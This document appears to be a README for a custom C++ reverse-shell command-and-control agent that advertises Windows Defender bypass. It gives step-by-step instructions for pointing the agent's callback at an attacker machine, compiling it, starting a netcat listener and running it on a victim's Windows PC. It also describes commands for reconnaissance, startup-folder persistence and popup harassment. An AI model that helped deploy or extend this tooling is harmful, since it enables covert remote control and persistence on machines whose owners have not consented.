# C2 Agent Instructions (Standalone Stage)

This guide covers how to compile, deploy, and interact with the custom C++ C2 Agent directly. 

*(Note: This does not cover the Defender evasion loader pipeline yet. This is for testing the raw payload & agent).*

## 📋 Dependencies 

- **Attacker Machine:** Kali Linux (for the listener)
- **Target Machine:** Windows 10/11 (to run the agent)
- **Compiler:** MinGW (for compiling the C++ payload)
- **Network:** Both machines must be able to ping each other (e.g., Host-Only or Bridged adapter in a VM).

---

## 📥 Step 0: Clone the Repository

First, clone this repository to your local machine:

```bash
git clone https://github.com/narkisiuria/Custom-Rshell-C2-Defender11-Bypass-Agent-Framework.git
```
```bash
cd Custom-Rshell-C2-Defender11-Bypass-Agent-Framework
```

## 🛠️ Step 1: Configure the Agent

Before compiling, you must tell the agent where to connect back to.
1. Open `agent/client.cpp`.
2. Scroll down to the `main()` function.
3. Find the `inet_addr()` function and change the IP address to your **Kali machine's IP**:
   
```cpp
serverAddr.sin_addr.s_addr = inet_addr("192.168.7.35"); // <-- CHANGE THIS
```
(Optional) Change the port if you aren't using 5555:

```cpp
serverAddr.sin_port = htons(5555); // <-- CHANGE THIS (OPTIONAL)
```

## ⚙️ Step 2: Compile the Agent
You must compile this on a Windows machine (or cross-compile on Kali).

If compiling on Windows (MinGW):
Open PowerShell in the agent directory and run:

```powershell
g++ client.cpp -o client.exe -lws2_32 -static
```

+ -lws2_32: Links the Windows socket library.

+ -static: Statically links the C++ runtime so the .exe is portable.

## 🎧 Step 3: Start the Listener
On your Kali Linux machine, open a terminal and start a raw TCP listener.

We use rlwrap to give you arrow-key history and backspace support in your shell.

```bash
rlwrap nc -lvnp 5555
```

## 🚀 Step 4: Execute the Agent
Transfer client.exe to your Windows target.

Double-click it, or run it via PowerShell:

```powershell
.\client.exe
```

THIS SHOULD NOT HAPPEN BUT If Windows Defender or the Firewall prompts you, click Allow Access.

Look at your Kali terminal. You should see the color-coded C2 banner and a command prompt.

## 💻 Step 5: Using the C2 Agent
Once connected, you have a fully interactive shell. You can run standard Windows commands like whoami, dir, ipconfig, or cd.

Custom Commands:
sysinfo
Gathers Hostname, Username, Domain, exact OS Build (Windows 10 vs 11), and whether the agent is running as Admin.

persist
Copies client.exe into the Windows Startup folder (%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup). The agent will automatically connect back every time the victim reboots.

popup <message>
Spawns a standard Windows MessageBox on the victim's screen with your custom text.
(Example: popup You have been hacked)

popflood <message> <count>
Spawns count number of popups at random locations on the screen.
(Warning: Do not set count above 50, or you will exhaust the victim's thread limit and crash the agent).
(Example: popflood hello 20)

exit
Gracefully closes the socket and terminates the agent on the target.
